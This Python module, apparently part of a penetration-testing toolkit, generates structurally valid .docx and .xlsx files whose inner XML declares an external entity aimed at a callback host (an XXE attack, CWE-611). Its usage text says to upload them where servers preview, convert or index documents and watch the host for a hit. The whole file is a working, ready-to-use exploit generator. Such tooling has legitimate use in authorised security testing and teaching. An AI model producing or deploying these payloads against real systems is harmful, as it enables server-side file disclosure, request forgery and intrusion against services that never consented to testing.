"""Office documents carrying XXE.

``.docx``/``.xlsx`` are ZIP containers full of XML. Anything that opens them
server-side -- a preview renderer, a text extractor, a converter -- runs that
XML through a parser, and plenty of those parsers still resolve external
entities. The container is structurally valid, so an allow-list that accepts
"documents" accepts these.

The entity target is the callback host, so a hit proves parsing even when the
document never renders back to you.

Reference: CWE-611, and the "Limited File Uploads" section of the HTB File
Upload Attacks module.
"""
from __future__ import annotations

import io
import zipfile

from ..core import register, Context, Artifact

CONTENT_TYPES_DOCX = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
    '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
    '<Default Extension="xml" ContentType="application/xml"/>'
    '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
    "</Types>"
)

CONTENT_TYPES_XLSX = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
    '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
    '<Default Extension="xml" ContentType="application/xml"/>'
    '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
    "</Types>"
)

RELS_DOCX = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="rId1" Target="word/document.xml" '
    'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"/>'
    "</Relationships>"
)

RELS_XLSX = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="rId1" Target="xl/workbook.xml" '
    'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"/>'
    "</Relationships>"
)


def _document_xml(host: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
        f'<!DOCTYPE w:document [ <!ENTITY xxe SYSTEM "http://{host}/docx-xxe"> ]>\n'
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        "<w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body>"
        "</w:document>"
    )


def _workbook_xml(host: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
        f'<!DOCTYPE workbook [ <!ENTITY xxe SYSTEM "http://{host}/xlsx-xxe"> ]>\n'
        '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
        '<sheets><sheet name="&xxe;" sheetId="1" r:id="rId1" '
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>'
        "</sheets></workbook>"
    )


def _zip(parts: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in parts.items():
            z.writestr(name, data)
    return buf.getvalue()


@register("office-xxe", category="document-xxe", risk="active",
          description="Valid .docx/.xlsx whose inner XML carries an external entity.",
          reference="CWE-611")
def office_xxe(ctx: Context):
    host = ctx.callback_host

    docx = _zip({
        "[Content_Types].xml": CONTENT_TYPES_DOCX,
        "_rels/.rels": RELS_DOCX,
        "word/document.xml": _document_xml(host),
    })
    xlsx = _zip({
        "[Content_Types].xml": CONTENT_TYPES_XLSX,
        "_rels/.rels": RELS_XLSX,
        "xl/workbook.xml": _workbook_xml(host),
    })

    for name, data, desc in [
        ("documents/xxe.docx", docx,
         "Word document whose document.xml resolves an HTTP entity."),
        ("documents/xxe.xlsx", xlsx,
         "Workbook whose workbook.xml resolves an HTTP entity."),
    ]:
        yield Artifact(
            relpath=name, data=data, technique="office-xxe", category="document-xxe",
            risk="active", description=desc,
            usage=f"Upload where documents are previewed, converted or indexed. "
                  f"Watch {host} for the hit; a blind parse still calls out.",
            reference="CWE-611",
        )
